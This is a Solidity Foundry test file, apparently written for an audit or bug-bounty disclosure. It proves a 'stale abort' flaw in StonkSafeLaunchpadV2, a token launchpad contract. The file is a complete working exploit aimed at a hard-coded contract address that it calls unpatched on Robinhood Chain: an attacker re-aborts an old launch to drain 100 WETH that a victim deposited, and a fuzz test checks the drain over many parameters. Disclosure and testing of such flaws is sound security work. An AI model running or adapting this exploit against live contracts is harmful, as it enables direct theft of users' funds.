// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface Vm {
    function writeFile(string calldata path, string calldata data) external;
    function prank(address msgSender) external;
    function deal(address who, uint256 newBalance) external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

interface IStonkSafeLaunchpadV2 {
    struct CreateParams {
        address token;
        string name;
        string symbol;
        uint256 supply;
        bytes32 vanitySalt;
        uint64 startMcapUsd8;
        uint64 gradMcapUsd8;
        uint16 startTaxBps;
        uint16 taxDecayPerMinuteBps;
        bool sellsEnabled;
        uint32 bufferSecs;
        uint8 unsoldMode;
        bool eoaOnly;
        bool openEnded;
        uint16 postTaxBps;
        uint8 bondVenue;
        uint32 maxBuyPpm;
    }

    function createLaunch(CreateParams calldata p) external payable returns (uint256 id, address token);
    function arm(uint256 id, uint256 supplyWei) external;
    function abort(uint256 id) external;
    function launchCount() external view returns (uint256);
    function launchIdOfToken(address token) external view returns (uint256);
}

/// Proof-of-concept for the unpatched external-token stale-abort bug (C-01) on
/// StonkSafeLaunchpadV2 generation 1 (code size 24257) on Robinhood Chain.
///
/// Padding: the pad's abort(id) clears launchIdOfToken[token] and transfers its whole
/// ERC20 balance of token to the creator, with no aborted-already guard and no
/// launchIdOfToken current-launch check.
///
/// 1. Attacker squats external token WETH (not the pad's quote STONK) with a zero-trade
///    launch and aborts it (launch fee is zero on V2 pads).
/// 2. Victim launches the same external token and arms 100 WETH supply into the pad,
///    intending it for their own launch.
/// 3. Attacker calls abort() again on their stale, already-aborted launch id. The pad
///    transfers the victim's entire 100 WETH balance to the attacker and clears the
///    victim's launchIdOfToken mapping.
contract StonkSafeLaunchPoC {
    address constant PAD = 0x8f6782c5Aa37804d08a9b7bf3984Ff3245Fd6cD4; // StonkSafeLaunchpadV2 STONK lane, code 24257 (unpatched)
    address constant STONK_QUOTE = 0xe934e36A439C94017B64a3FecE66AF12099aBF50;
    address constant WETH = 0x0Bd7D308f8E1639FAb988df18A8011f41EAcAD73;
    address constant ATTACKER = 0x0000000000000000000000000000000000001234;
    address constant VICTIM = 0x0000000000000000000000000000000000005678;

    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function _params() internal pure returns (IStonkSafeLaunchpadV2.CreateParams memory p) {
        p.token = WETH;
        p.startMcapUsd8 = 1e11; // $1,000 (in-bounds)
        p.gradMcapUsd8 = 5e12;  // $50,000 (in-bounds)
        p.startTaxBps = 1000;
        p.taxDecayPerMinuteBps = 100; // 10-min window
        p.sellsEnabled = false;
    }

    function _run(uint64 startM, uint64 gradM, uint16 startTax, bool writeEvidence) internal {
        uint64 sM = uint64(1e11 + (uint256(startM) % (1e14 - 1e11 + 1)));
        uint64 gM = uint64(5e12 + (uint256(gradM) % (1e15 - 5e12 + 1)));
        if (gM <= sM) gM = uint64(uint256(sM) + 5e12);
        uint16 st = uint16(1000 + (uint256(startTax) % 90) * 100);
        IStonkSafeLaunchpadV2.CreateParams memory p = _params();
        p.startMcapUsd8 = sM;
        p.gradMcapUsd8 = gM;
        p.startTaxBps = st;

        require(IWETH(WETH).balanceOf(PAD) == 0, "pad WETH not zero initially");
        require(IStonkSafeLaunchpadV2(PAD).launchIdOfToken(WETH) == 0, "WETH already in use");

        // 1. attacker squats WETH with a zero-trade external-token launch and aborts it
        vm.prank(ATTACKER);
        (uint256 id1, address t1) = IStonkSafeLaunchpadV2(PAD).createLaunch(p);
        require(t1 == WETH, "squat token");
        vm.prank(ATTACKER);
        IStonkSafeLaunchpadV2(PAD).abort(id1);

        // 2. victim launches WETH externally and arms 100 WETH supply into the pad
        vm.deal(VICTIM, 100 ether);
        vm.prank(VICTIM);
        IWETH(WETH).deposit{value: 100 ether}();
        vm.prank(VICTIM);
        IERC20(WETH).approve(PAD, type(uint256).max);
        vm.prank(VICTIM);
        (uint256 id2, address t2) = IStonkSafeLaunchpadV2(PAD).createLaunch(p);
        require(t2 == WETH && id2 == id1 + 1, "victim launch");
        vm.prank(VICTIM);
        IStonkSafeLaunchpadV2(PAD).arm(id2, 100 ether);
        require(IERC20(WETH).balanceOf(PAD) == 100 ether, "victim supply not in pad");
        require(IStonkSafeLaunchpadV2(PAD).launchIdOfToken(WETH) == id2, "victim mapping");

        // 3. attacker aborts stale id1 again -> sweeps the victim's whole WETH balance
        uint256 before = IERC20(WETH).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IStonkSafeLaunchpadV2(PAD).abort(id1);

        uint256 got = IERC20(WETH).balanceOf(ATTACKER) - before;
        require(got == 100 ether, "attacker did not receive victim WETH");
        require(IERC20(WETH).balanceOf(PAD) == 0, "pad still holds WETH");
        require(IStonkSafeLaunchpadV2(PAD).launchIdOfToken(WETH) == 0, "victim mapping not cleared");

        if (writeEvidence) {
            string memory out = string.concat(
                "stale_abort_poc_success block=", _str(block.number),
                " pad=", _toHex(PAD),
                " id_squat=", _str(id1),
                " id_victim=", _str(id2),
                " attacker_weth_wei=", _str(got),
                " victim_weth_wei_lost=", _str(100 ether)
            );
            vm.writeFile("evidence/poc_result.txt", out);
        }
    }

    function test_exploit_stale_abort_steals_victim_supply() public {
        _run(1e11, 5e12, 1000, true);
    }

    function testFuzz_stale_abort_steals_valid_params(uint64 startM, uint64 gradM, uint16 startTax) public {
        _run(startM, gradM, startTax, false);
    }

    function _str(uint256 v) internal pure returns (string memory) {
        if (v == 0) return "0";
        uint256 t = v; uint256 n;
        while (t != 0) { n++; t /= 10; }
        bytes memory b = new bytes(n);
        while (v != 0) { n--; b[n] = bytes1(uint8(48 + v % 10)); v /= 10; }
        return string(b);
    }

    function _toHex(address a) internal pure returns (string memory) {
        bytes16 sym = "0123456789abcdef";
        bytes20 x = bytes20(a);
        bytes memory out = new bytes(42);
        out[0] = "0"; out[1] = "x";
        for (uint256 i = 0; i < 20; i++) {
            out[2 + i*2] = sym[uint8(x[i] >> 4)];
            out[3 + i*2] = sym[uint8(x[i] & 0x0f)];
        }
        return string(out);
    }
}
